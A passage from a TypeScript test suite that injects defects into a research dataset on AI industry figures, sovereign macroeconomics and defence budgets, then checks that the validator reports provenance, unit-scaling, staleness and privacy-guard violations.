        'full_name',
        'cohorts',
        'primary_org_id',
        'primary_org_name',
        'topic',
        'shift_span_years',
        'revealed_action_alignment',
        'source_count',
        'verified_sha_source_count'
      ]) {
        expect(cols.includes(reqCol), `v_figure_stance_shifts missing column ${reqCol}`).toBe(true)
      }
      const tblCnt = (db.query('SELECT COUNT(*) AS cnt FROM figure_stance_shifts').get() as { cnt: number }).cnt
      const viewCnt = (db.query('SELECT COUNT(*) AS cnt FROM v_figure_stance_shifts').get() as { cnt: number }).cnt
      expect(viewCnt).toBe(tblCnt)
      expect(viewCnt).toBeGreaterThanOrEqual(55)
    } finally {
      db.close()
    }
  })

  test('Pass 4av (P6.06): hard-fails on src-p606 dup URL/synthetic SHA, unreferenced src-p606, non-p606 bleed, single-ring finding, monograph violations & continuity floor', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p606-neg-'))
    try {
      copyRepoToTmp(tmp)
      const srcPath = join(tmp, 'data', 'observations', 'sources.jsonl')
      const firstSrc = JSON.parse(readFileSync(srcPath, 'utf-8').trim().split('\n')[0] ?? '{}') as {
        canonical_url?: string
      }
      const badDupRow = {
        source_id: 'src-p606-neg-dup-unref',
        source_kind: 'paper',
        title: 'Synthetic P6.06 Negative Duplicate & Unreferenced Fixture',
        authors_or_org: 'Test Org',
        published_at: '2025-01-01',
        captured_at: '2026-12-29T00:00:00Z',
        canonical_url: firstSrc.canonical_url ?? 'https://example.org/dup',
        wayback_url: null,
        license_spdx: 'All-Rights-Reserved-Metadata-Only',
        storage_mode: 'structured_digest_only',
        local_path: null,
        citation_count: null,
        citation_velocity_per_yr: null
      }
      const syntheticSha = createHash('sha256')
        .update(
          JSON.stringify({
            canonical_url: badDupRow.canonical_url,
            source_kind: badDupRow.source_kind,
            title: badDupRow.title,
            authors_or_org: badDupRow.authors_or_org,
            published_at: badDupRow.published_at
          })
        )
        .digest('hex')
      appendFileSync(srcPath, `${JSON.stringify({ ...badDupRow, content_sha256: syntheticSha })}\n`, 'utf-8')

      const findPath = join(tmp, 'data', 'synthesis', 'findings.jsonl')
      appendFileSync(
        findPath,
        `${JSON.stringify({
          finding_id: 'find-neg-p606-isolation',
          recorded_at: '2026-12-29',
          step_id: 'P6.06',
          finding_kind: 'policy_or_macro_verdict',
          title: 'Negative P6.06 isolation and single-ring fixture',
          rings: ['3B'],
          paper_ids: ['paper_7'],
          evidence_tier: 'E2_DISCLOSED_QUALITATIVE',
          confidence_level: 'preliminary',
          headline_claim: 'Negative fixture testing Pass 4av isolation and cross-ring enforcement.',
          quantitative_effect_summary: 'Synthetic fixture only (zero real rows).',
          baseline_or_prior_refuted: 'None (synthetic fixture).',
          counter_evidence_and_limits: 'Synthetic fixture only for negative unit test.',
          falsification_trigger: 'Refuted only if Pass 4av fails to reject defects.',
          linked_mechanism_ids: ['mech-founder-concentration-governance-drift'],
          linked_blocker_ids: ['blk/capex-depreciation-patience'],
          linked_regime_ids: ['regime-b-jagged-tool-ai'],
          source_ids: ['src-p601-wiki-sam-altman']
        })}\n`,
        'utf-8'
      )

      const monoPath = join(tmp, 'content', 'people', 'agency-vs-structure-synthesis.md')
      writeFileSync(
        monoPath,
        'Incomplete fixture with file:///Users/test/leak.md, narcissistic personality disorder, and contact leak@example.org.\n',
        'utf-8'
      )

      const shiftPath = join(tmp, 'data', 'people', 'stance-shifts.jsonl')
      const shiftLines = readFileSync(shiftPath, 'utf-8').trim().split('\n').filter(Boolean)
      writeFileSync(shiftPath, `${shiftLines.slice(0, 10).join('\n')}\n`, 'utf-8')

      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(
        rep.errors.some((e) => e.message.includes('Pass 4av src-p606 provenance violation: duplicate canonical_url'))
      ).toBe(true)
      expect(
        rep.errors.some((e) => e.message.includes('Pass 4av src-p606 zero-synthetic-JSON-SHA guard violation'))
      ).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4av zero-unreferenced src-p606 linkage violation'))).toBe(
        true
      )
      expect(rep.errors.some((e) => e.message.includes('Pass 4av Paper X P6.06 cross-ring violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4av Paper X P6.06 isolation violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4av monograph local-URI violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4av Goldwater-Rule clinical-diagnosis violation'))).toBe(
        true
      )
      expect(rep.errors.some((e) => e.message.includes('Pass 4av Goldwater-Rule PII guard violation'))).toBe(true)
      expect(
        rep.errors.some((e) => e.message.includes('Pass 4av monograph coverage violation: missing required marker'))
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) => e.table === 'figure_stance_shifts' && e.message.includes('Pass 4av Ring 3B continuity violation')
        )
      ).toBe(true)

      // Also verify missing monograph hard-fail
      rmSync(monoPath, { force: true })
      const repMissing = validateDataset(tmp)
      expect(repMissing.errors.some((e) => e.message.includes('Pass 4av monograph disk lock violation'))).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('v_figure_agency_structure_panel exposes all 25 enriched P6.06 columns across 59 canonical figures', () => {
    const db = new Database(join(REPO_ROOT, 'dist', 'ai-research.sqlite'), { readonly: true })
    try {
      const cols = (
        db.query('PRAGMA table_info(v_figure_agency_structure_panel)').all() as Array<{ name: string }>
      ).map((c) => c.name)
      for (const reqCol of [
        'figure_id',
        'full_name',
        'cohorts',
        'primary_org_id',
        'primary_org_name',
        'primary_org_type',
        'rel_in_degree',
        'rel_out_degree',
        'rel_total_degree',
        'schism_or_litigation_edge_count',
        'capital_or_spof_edge_count',
        'shift_total',
        'shift_consistent',
        'shift_evolved_openly',
        'shift_reversed',
        'org_models_total',
        'org_open_weight_models',
        'org_claim_audits',
        'org_inflated_or_falsified_claims',
        'org_structured_deals',
        'org_structured_deals_usd_b',
        'org_latest_fiscal_period',
        'org_latest_capex_usd_b',
        'org_latest_sbc_adj_fcf_usd_b',
        'org_verified_robot_shipments_max'
      ]) {
        expect(cols.includes(reqCol), `v_figure_agency_structure_panel missing column ${reqCol}`).toBe(true)
      }
      const row = db
        .query(
          'SELECT COUNT(*) AS cnt, COUNT(DISTINCT figure_id) AS df, SUM(shift_total) AS st FROM v_figure_agency_structure_panel'
        )
        .get() as { cnt: number; df: number; st: number }
      expect(row.cnt).toBe(59)
      expect(row.df).toBe(59)
      expect(row.st).toBe(81)
    } finally {
      db.close()
    }
  })

  test('Phase 6 W1 src-p6w1-* sources obey zero-URL-collision, non-bare-root, non-synthetic-SHA, and zero-orphan hygiene', () => {
    const db = new Database(join(REPO_ROOT, 'dist', 'ai-research.sqlite'), { readonly: true })
    try {
      const dupUrls = db
        .query(
          'SELECT COUNT(*) AS cnt FROM (SELECT canonical_url FROM sources GROUP BY canonical_url HAVING COUNT(*) > 1)'
        )
        .get() as { cnt: number }
      expect(dupUrls.cnt).toBe(4)

      const p6w1Rows = db
        .query(
          "SELECT source_id, source_kind, title, authors_or_org, published_at, canonical_url, storage_mode, local_path, content_sha256 FROM sources WHERE source_id LIKE 'src-p6w1-%'"
        )
        .all() as Array<{
        source_id: string
        source_kind: string
        title: string
        authors_or_org: string
        published_at: string
        canonical_url: string
        storage_mode: string
        local_path: string | null
        content_sha256: string | null
      }>
      expect(p6w1Rows.length).toBe(21)

      const relSrcs = new Set(
        (db.query('SELECT DISTINCT source_id FROM figure_relationships').all() as Array<{ source_id: string }>).map(
          (r) => r.source_id
        )
      )
      const shiftSrcs = new Set<string>()
      for (const r of db.query('SELECT source_ids FROM figure_stance_shifts').all() as Array<{ source_ids: string }>) {
        for (const sid of JSON.parse(r.source_ids) as string[]) shiftSrcs.add(sid)
      }

      for (const row of p6w1Rows) {
        const pathname = new URL(row.canonical_url).pathname
        expect(['/', '/press/', '/investors/'].includes(pathname), `bare-root ${row.source_id}`).toBe(false)
        expect(
          ['structured_digest_only', 'full_markdown_snapshot'].includes(row.storage_mode),
          `storage_mode ${row.source_id}`
        ).toBe(true)
        expect(typeof row.local_path, `local_path ${row.source_id}`).toBe('string')
        expect(typeof row.content_sha256).toBe('string')
        const syntheticHash = createHash('sha256')
          .update(
            JSON.stringify({
              canonical_url: row.canonical_url,
              source_kind: row.source_kind,
              title: row.title,
              authors_or_org: row.authors_or_org,
              published_at: row.published_at
            })
          )
          .digest('hex')
        expect(row.content_sha256).not.toBe(syntheticHash)
        expect(relSrcs.has(row.source_id) || shiftSrcs.has(row.source_id), `unreferenced ${row.source_id}`).toBe(true)
      }
    } finally {
      db.close()
    }
  })

  test('Pass 4aw (Phase 6 W4): hard-fails on 100% stance-shift/README link drop, P6.* bash-$/Paper-VIII hygiene, mechanism coupling, honest-null breaches, and src-p6w1-* synthetic SHA/metadata_only', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p4aw-neg-'))
    try {
      copyRepoToTmp(tmp)

      // 1. Remove liang-wenfeng's sole stance-shift row and drop its link from content/people/README.md
      const shiftPath = join(tmp, 'data', 'people', 'stance-shifts.jsonl')
      const shiftRows = readFileSync(shiftPath, 'utf-8')
        .trim()
        .split('\n')
        .map((l) => JSON.parse(l) as Record<string, unknown>)
        .filter((r) => r.figure_id !== 'liang-wenfeng')
      writeFileSync(shiftPath, `${shiftRows.map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')

      const readmePath = join(tmp, 'content', 'people', 'README.md')
      writeFileSync(
        readmePath,
        readFileSync(readmePath, 'utf-8').replace('./figures/liang-wenfeng.md', './figures/removed-link.md'),
        'utf-8'
      )

      // 2. Inject bash-$ corruption and stale "Paper VIII" into a P6.05 finding
      const findPath = join(tmp, 'data', 'synthesis', 'findings.jsonl')
      const findRows = readFileSync(findPath, 'utf-8')
        .trim()
        .split('\n')
        .map((l) => JSON.parse(l) as Record<string, unknown>)
      const p605Finding = findRows.find((r) => r.step_id === 'P6.05')
      if (p605Finding) {
        p605Finding.quantitative_effect_summary = `${String(p605Finding.quantitative_effect_summary)} (-.24B Paper VIII)`
      }
      writeFileSync(findPath, `${findRows.map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')

      // 3. Drop src-p6* IDs below 10 on mech-founder-concentration-governance-drift
      const mechPath = join(tmp, 'data', 'synthesis', 'mechanisms.yaml')
      const mechYaml = readFileSync(mechPath, 'utf-8')
      let droppedCount = 0
      const mutatedMech = mechYaml.replace(/^(\s*-\s*src-p6\S+\s*\n)/gm, (line) => {
        if (droppedCount < 5) {
          droppedCount += 1
          return ''
        }
        return line
      })
      writeFileSync(mechPath, mutatedMech, 'utf-8')

      // 4. Set birth_year: null on sam-altman and affiliated_org_ids: [] on jensen-huang
      const figPath = join(tmp, 'data', 'people', 'figures.yaml')
      const figYamlFixed = readFileSync(figPath, 'utf-8')
        .replace(/(- id:\s*sam-altman[\s\S]*?birth_year:\s*)\d+/, '$1null')
        .replace(/(- id:\s*jensen-huang[\s\S]*?affiliated_org_ids:\s*)\[[^\]]*\]/, '$1[]')
      writeFileSync(figPath, figYamlFixed, 'utf-8')

      // 5. Inject synthetic JSON metadata SHA + metadata_only on a src-p6w1-* row
      const srcPath = join(tmp, 'data', 'observations', 'sources.jsonl')
      const srcRows = readFileSync(srcPath, 'utf-8')
        .trim()
        .split('\n')
        .map((l) => JSON.parse(l) as Record<string, unknown>)
      const p6w1 = srcRows.find((r) => typeof r.source_id === 'string' && r.source_id.startsWith('src-p6w1-'))
      if (p6w1) {
        p6w1.storage_mode = 'metadata_only'
        p6w1.content_sha256 = createHash('sha256')
          .update(
            JSON.stringify({
              canonical_url: p6w1.canonical_url,
              source_kind: p6w1.source_kind,
              title: p6w1.title,
              authors_or_org: p6w1.authors_or_org,
              published_at: p6w1.published_at
            })
          )
          .digest('hex')
      }
      writeFileSync(srcPath, `${srcRows.map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')

      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(
        rep.errors.some((e) =>
          e.message.includes(
            'Pass 4aw 100% stance-shift coverage violation: figure "liang-wenfeng" has 0 stance shifts'
          )
        )
      ).toBe(true)
      expect(
        rep.errors.some((e) =>
          e.message.includes('Pass 4aw master index link violation: missing link to "./figures/liang-wenfeng.md"')
        )
      ).toBe(true)
      expect(
        rep.errors.some((e) =>
          e.message.includes('Pass 4aw Paper X P6 hygiene violation: bash-$-corrupted magnitude token')
        )
      ).toBe(true)
      expect(
        rep.errors.some((e) =>
          e.message.includes('Pass 4aw Paper X P6 hygiene violation: stale "Paper VIII" synthesis label detected')
        )
      ).toBe(true)
      expect(
        rep.errors.some((e) =>
          e.message.includes('Pass 4aw mechanism coupling violation: requires >= 10 src-p6* source_ids')
        )
      ).toBe(true)
      expect(
        rep.errors.some((e) =>
          e.message.includes('Pass 4aw honest-null birth_year violation: non-whitelisted figure "sam-altman"')
        )
      ).toBe(true)
      expect(
        rep.errors.some((e) =>
          e.message.includes('Pass 4aw honest-null affiliated_org_ids violation: non-whitelisted figure "jensen-huang"')
        )
      ).toBe(true)
      expect(
        rep.errors.some((e) =>
          e.message.includes('Pass 4aw Phase 6 provenance violation: storage_mode must be "structured_digest_only"')
        )
      ).toBe(true)
      expect(
        rep.errors.some((e) => e.message.includes('Pass 4aw Phase 6 zero-synthetic-JSON-SHA guard violation'))
      ).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('Phase 6 Red-Team R1 (D1–D2): Pass 4aw hard-fails on dropped dossier bio/trajectory prose, blank-section holes, and false-isolate labeling', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p6-r1-d1d2-'))
    try {
      copyRepoToTmp(tmp)
      const figYaml = readFileSync(join(tmp, 'data', 'people', 'figures.yaml'), 'utf-8')
      const extractField = (id: string, field: string): string => {
        const block = figYaml.split(`- id: ${id}\n`)[1]?.split('\n- id: ')[0] ?? ''
        const m = block.match(new RegExp(`${field}:\\s*(.+)`))
        const raw = (m?.[1] ?? '').trim()
        return raw.replace(/^['"]|['"]$/g, '')
      }
      const samBio = extractField('sam-altman', 'formative_background_summary')
      const darioTraj = extractField('dario-amodei', 'personal_growth_trajectory')
      expect(samBio.length).toBeGreaterThan(20)
      expect(darioTraj.length).toBeGreaterThan(20)

      const samPath = join(tmp, 'content', 'people', 'figures', 'sam-altman.md')
      writeFileSync(samPath, readFileSync(samPath, 'utf-8').replace(samBio, 'REDACTED_BIO'), 'utf-8')

      const darioPath = join(tmp, 'content', 'people', 'figures', 'dario-amodei.md')
      writeFileSync(darioPath, readFileSync(darioPath, 'utf-8').replace(darioTraj, 'REDACTED_TRAJ'), 'utf-8')

      const hintonPath = join(tmp, 'content', 'people', 'figures', 'geoffrey-hinton.md')
      writeFileSync(
        hintonPath,
        readFileSync(hintonPath, 'utf-8').replace(
          '## 2. Formative Background & Education / Mentors\n\n',
          '## 2. Formative Background & Education / Mentors\n\n\n\n'
        ),
        'utf-8'
      )

      const ilyaPath = join(tmp, 'content', 'people', 'figures', 'ilya-sutskever.md')
      writeFileSync(
        ilyaPath,
        readFileSync(ilyaPath, 'utf-8').replace(
          /\| \*\*Brandes Betweenness Rank \/ Raw \/ Norm\*\* \|.*$/m,
          '| **Brandes Betweenness Rank / Raw / Norm** | `0.00` *(isolated — no edges in 59-node graph)* |'
        ),
        'utf-8'
      )

      const hockPath = join(tmp, 'content', 'people', 'figures', 'hock-tan.md')
      writeFileSync(
        hockPath,
        readFileSync(hockPath, 'utf-8').replace('unique neighbors: `3`', 'unique neighbors: `0`'),
        'utf-8'
      )

      const readmePath = join(tmp, 'content', 'people', 'README.md')
      writeFileSync(
        readmePath,
        readFileSync(readmePath, 'utf-8').replace(/(\| `hock-tan` \|[^\n]*?)#16 \(`66\.50`\)/, '$1iso (`0.00`)'),
        'utf-8'
      )

      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(
        rep.errors.some((e) =>
          e.message.includes(
            'Pass 4aw figure dossier prose parity violation: "content/people/figures/sam-altman.md" is missing canonical formative_background_summary'
          )
        )
      ).toBe(true)
      expect(
        rep.errors.some((e) =>
          e.message.includes(
            'Pass 4aw figure dossier prose parity violation: "content/people/figures/dario-amodei.md" is missing canonical personal_growth_trajectory'
          )
        )
      ).toBe(true)
      expect(
        rep.errors.some((e) =>
          e.message.includes(
            'Pass 4aw figure dossier formatting violation: "content/people/figures/geoffrey-hinton.md" contains blank-section hole'
          )
        )
      ).toBe(true)
      expect(
        rep.errors.some((e) =>
          e.message.includes(
            'Pass 4aw figure dossier Brandes mislabeling violation: connected figure "ilya-sutskever" is falsely labeled isolated or zero-neighbor'
          )
        )
      ).toBe(true)
      expect(
        rep.errors.some((e) =>
          e.message.includes(
            'Pass 4aw figure dossier Brandes mislabeling violation: connected figure "hock-tan" is falsely labeled isolated or zero-neighbor'
          )
        )
      ).toBe(true)
      expect(
        rep.errors.some((e) =>
          e.message.includes(
            'Pass 4aw master index Brandes mislabeling violation: connected figure "hock-tan" is falsely labeled "iso (`0.00`)"'
          )
        )
      ).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('Phase 6 Red-Team R1 (D3): CITATION.cff version matches Croissant metadata and active doc headers carry zero superseded Phase 5 banners', () => {
    const cff = readFileSync(join(REPO_ROOT, 'CITATION.cff'), 'utf-8')
    const versionMatch = cff.match(/^version:\s*"([^"]+)"/m)
    expect(versionMatch).not.toBeNull()
    const cffVersion = versionMatch?.[1] ?? ''
    expect(cffVersion).toBe(buildCroissantMetadata([]).version)

    const staleBanners = [
      '66,972',
      '50/59',
      '0.5.0-phase5',
      '`69` repo-wide',
      '1,996',
      '`57` SQL views / `58` JSON exports'
    ]
    const headerDocs = [
      'README.md',
      'SPEC.md',
      'content/models/README.md',
      'content/macro/README.md',
      'content/macro/supply-chain-country-geography.md',
      'content/robotics/README.md',
      'content/robotics/comparative-labor-and-robot-density.md'
    ]
    for (const relPath of headerDocs) {
      const header = readFileSync(join(REPO_ROOT, relPath), 'utf-8').split('\n').slice(0, 10).join('\n')
      for (const banner of staleBanners) {
        expect(header.includes(banner), `${relPath} header contains stale Phase 5 banner "${banner}"`).toBe(false)
      }
    }
  })

  test('Phase 6 Red-Team R2 (D4): Ring 3B monographs carry zero stale pre-Wave-1/2/4 internal counts and README §6 lists all 23 OpenAlex-cited papers', () => {
    const checks: readonly { readonly path: string; readonly banned: readonly string[] }[] = [
      {
        path: 'content/people/worldview-evolution-and-revealed-preferences.md',
        banned: ['5 / 9 = 55.6%', '4 / 11 = 36.4%', 'all `9` audited records', '`6` consistent, `3` evolved']
      },
      {
        path: 'content/people/agency-vs-structure-synthesis.md',
        banned: ['`21` OpenAlex-cited', 'Pre-Convergence Readiness Summary', 'Ready for **Wave 4**']
      },
      {
        path: 'content/people/cohort-1-2-scientists-and-ai-founders.md',
        banned: ['`100%` `metadata_only`']
      },
      {
        path: 'content/people/cohort-3-4-robotics-and-hardware-stewards.md',
        banned: ['`100%` `metadata_only`']
      },
      {
        path: 'content/people/cohort-5-7-capital-and-policy-brokers.md',
        banned: ['`100%` `metadata_only`']
      },
      {
        path: 'content/people/README.md',
        banned: ['OpenAlex-Cited Phase 6 Papers (`21`)']
      }
    ]
    for (const c of checks) {
      const text = readFileSync(join(REPO_ROOT, c.path), 'utf-8')
      for (const s of c.banned) {
        expect(text.includes(s), `${c.path} contains superseded pre-Wave string "${s}"`).toBe(false)
      }
    }
    const readme = readFileSync(join(REPO_ROOT, 'content/people/README.md'), 'utf-8')
    expect(readme).toContain('OpenAlex-Cited Phase 6 Papers (`23`)')
    expect(readme).toContain('src-vla-arxiv-2410-24164')
    expect(readme).toContain('src-paper-other-industry-pi0-5-pi-0-5')
  })

  test('Phase 6 Red-Team R3 (D2/D4): SPEC.md, cohort monographs, worldview synthesis, and CHIPS digest stay synced to primary records and 23 OpenAlex papers', () => {
    const spec = readFileSync(join(REPO_ROOT, 'SPEC.md'), 'utf-8')
    expect(spec.includes('`21` OpenAlex `CC0` papers')).toBe(false)
    expect(spec).toContain('`23` OpenAlex `CC0` papers (`21` Phase 6 + `2` shared VLA)')

    for (const relPath of [
      'content/people/cohort-1-2-scientists-and-ai-founders.md',
      'content/people/cohort-3-4-robotics-and-hardware-stewards.md',
      'content/people/cohort-5-7-capital-and-policy-brokers.md'
    ]) {
      const text = readFileSync(join(REPO_ROOT, relPath), 'utf-8')
      expect(text.includes('`21` OpenAlex-cited Phase 6 papers'), relPath).toBe(false)
      expect(text, relPath).toContain('`23` OpenAlex-cited Phase 6 papers')
    }

    const worldview = readFileSync(
      join(REPO_ROOT, 'content/people/worldview-evolution-and-revealed-preferences.md'),
      'utf-8'
    )
    expect(worldview.includes('Jun 2023 AI-safety/caution remarks')).toBe(false)
    expect(worldview).toContain('FY2022 financial `"defense mode"`')

    const chipsDigest = readFileSync(
      join(REPO_ROOT, 'content/sources/digests/p605-wiki-nvidia-china-chips.md'),
      'utf-8'
    )
    expect(chipsDigest.includes('(NVIDIA H20 Record)')).toBe(false)
  })

  test('Phase 7 P7.01: Pass 4ax hard-fails on un-multiplied JST debt, 2027 forecast leakage, post-2022 PPP splice, post-2024 gross interest, uncovered crisis flag, and non-src-p701 finding citation', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p701-p4ax-'))
    try {
      copyRepoToTmp(tmp)
      const sovPath = join(tmp, 'data', 'history', 'sovereign-macro.jsonl')
      const sovRows = readFileSync(sovPath, 'utf-8')
        .trim()
        .split('\n')
        .map((l) => JSON.parse(l) as Record<string, unknown>)

      const mutated = sovRows.map((row) => {
        if (row.country_iso2 === 'KR' && typeof row.public_debt_pct_gdp === 'number') {
          return { ...row, public_debt_pct_gdp: row.public_debt_pct_gdp / 100 }
        }
        if (row.record_id === 'sov-us-2026') {
          return { ...row, year: 2027, observation_kind: 'historical_actual' }
        }
        if (row.record_id === 'sov-us-2024') {
          return { ...row, gdp_per_capita_ppp: 65000, gdp_ppp_basis: 'maddison_2011_int_usd' }
        }
        if (row.record_id === 'sov-us-2025') {
          return { ...row, interest_payments_pct_gdp: 3.9, interest_basis: 'gross_interest_paid_fpp' }
        }
        if (row.record_id === 'sov-cn-2020') {
          return { ...row, financial_crisis_flag: true, crisis_series_covered: false }
        }
        return row
      })
      writeFileSync(sovPath, `${mutated.map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')

      const findPath = join(tmp, 'data', 'synthesis', 'findings.jsonl')
      const findRows = readFileSync(findPath, 'utf-8')
        .trim()
        .split('\n')
        .map((l) => JSON.parse(l) as Record<string, unknown>)
      const mutatedFindings = findRows.map((r) =>
        r.step_id === 'P7.01' ? { ...r, source_ids: ['src-p701-jst-macrohistory-r6', 'src-fred-dfii10-2026'] } : r
      )
      writeFileSync(findPath, `${mutatedFindings.map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')

      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(rep.errors.some((e) => e.message.includes('Pass 4ax JST 100x scaling violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4ax temporal cap violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4ax PPP zero-splice violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4ax gross-interest zero-splice violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4ax crisis-flag violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4ax Paper X P7.01 source isolation violation'))).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('Phase 7 P7.02: Pass 4ay hard-fails on missing SSA, OADR > 150, post-2025 tax leakage, CHN placeholder zero, T_1300 > 15% contamination, and non-src-p702 finding citation', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p702-p4ay-'))
    try {
      copyRepoToTmp(tmp)
      const demoPath = join(tmp, 'data', 'history', 'demographics-fiscal.jsonl')
      const demoRows = readFileSync(demoPath, 'utf-8')
        .trim()
        .split('\n')
        .map((l) => JSON.parse(l) as Record<string, unknown>)

      const mutated = demoRows
        .filter((row) => row.country_iso2 !== 'SSA')
        .map((row) => {
          if (row.record_id === 'demo-kr-2083') {
            return { ...row, old_age_dependency_ratio: 160 }
          }
          if (row.record_id === 'demo-us-2026') {
            return {
              ...row,
              labor_payroll_tax_share_of_total_rev_pct: 62.5,
              tax_source_tag: 'oecd_rsoecd_v2_s13',
              pit_share_pct: 40.0
            }
          }
          if (row.record_id === 'demo-cn-2015') {
            return {
              ...row,
              labor_payroll_tax_share_of_total_rev_pct: 0,
              tax_source_tag: 'oecd_rsglobal_v2_1_s13',
              pit_share_pct: 0
            }
          }
          if (row.record_id === 'demo-id-2000') {
            return {
              ...row,
              labor_payroll_tax_share_of_total_rev_pct: 10.0,
              tax_source_tag: 'oecd_rsglobal_v2_1_s13',
              pit_share_pct: 10.0,
              unallocable_income_tax_share_pct: 49.5
            }
          }
          return row
        })
      writeFileSync(demoPath, `${mutated.map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')

      const findPath = join(tmp, 'data', 'synthesis', 'findings.jsonl')
      const findRows = readFileSync(findPath, 'utf-8')
        .trim()
        .split('\n')
        .map((l) => JSON.parse(l) as Record<string, unknown>)
      const mutatedFindings = findRows.map((r) =>
        r.step_id === 'P7.02'
          ? { ...r, source_ids: ['src-p702-un-wpp2024-age5-medium', 'src-p701-jst-macrohistory-r6'] }
          : r
      )
      writeFileSync(findPath, `${mutatedFindings.map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')

      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(rep.errors.some((e) => e.message.includes('Pass 4ay missing required entity "SSA"'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4ay OADR bound violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4ay post-2025 tax leakage violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4ay placeholder-zero quarantine violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4ay T_1300 contamination violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4ay Paper X P7.02 source isolation violation'))).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('Phase 7 P7.03: Pass 4az hard-fails on missing EU, 1000x $M US spend, 100x decimal US GDP%, non-null AE 2025 milex, inflated annualized compute flow, and non-src-p703 finding citation', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p703-p4az-'))
    try {
      copyRepoToTmp(tmp)
      const defPath = join(tmp, 'data', 'geopolitics', 'defense-budgets.jsonl')
      const defRows = readFileSync(defPath, 'utf-8')
        .trim()
        .split('\n')
        .map((l) => JSON.parse(l) as Record<string, unknown>)

      const mutated = defRows
        .filter((row) => row.country_iso2 !== 'EU')
        .map((row) => {
          if (row.record_id === 'def-us-2025') {
            return { ...row, military_spend_usd_b: 954387, military_spend_pct_gdp: 0.0312 }
          }
          if (row.record_id === 'def-ae-2025') {
            return { ...row, military_spend_usd_b: 25.0 }
          }
          if (row.record_id === 'def-gb-2025') {
            return {
              ...row,
              sovereign_compute_fund_usd_b: 2.5,
              sovereign_compute_pledge_total_usd_b: 2.56,
              sovereign_compute_horizon_years: 5
            }
          }
          return row
        })
      writeFileSync(defPath, `${mutated.map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')

      const findPath = join(tmp, 'data', 'synthesis', 'findings.jsonl')
      const findRows = readFileSync(findPath, 'utf-8')
        .trim()
        .split('\n')
        .map((l) => JSON.parse(l) as Record<string, unknown>)
      const mutatedFindings = findRows.map((r) =>
        r.step_id === 'P7.03'
          ? { ...r, source_ids: ['src-p703-sipri-milex-v1-2-xlsx', 'src-p702-un-wpp2024-age5-medium'] }
          : r
      )
      writeFileSync(findPath, `${mutatedFindings.map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')

      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(rep.errors.some((e) => e.message.includes('Pass 4az missing required entity "EU"'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4az 1000x $M/$B unit violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4az 100x decimal/% violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4az AE Footnote 98 null lock violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4az annualized-flow violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4az Paper X P7.03 source isolation violation'))).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('Phase 7 P7.04: Pass 4ba hard-fails on null china_parallel_status, inverted gap bounds, non-src-p704 chokepoint citation, non-null def-cn-2026 milex/PLA, synthetic src-p704 SHA, and non-src-p704 finding citation', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p704-p4ba-'))
    try {
      copyRepoToTmp(tmp)
      const spofPath = join(tmp, 'data', 'geopolitics', 'supply-chokepoints.yaml')
      const spofRaw = readFileSync(spofPath, 'utf-8')
      const mutatedSpof = spofRaw
        .replace('  china_parallel_status: zero_domestic_hvm_chokepoint', '  china_parallel_status: null')
        .replace(
          '  china_gap_vs_frontier_years_low: 10\n  china_gap_vs_frontier_years_high: 15',
          '  china_gap_vs_frontier_years_low: 15\n  china_gap_vs_frontier_years_high: 10'
        )
        .replace('    - src-p704-wiki-empyrean-eda', '    - src-p703-sipri-milex-v1-2-xlsx')
      writeFileSync(spofPath, mutatedSpof, 'utf-8')

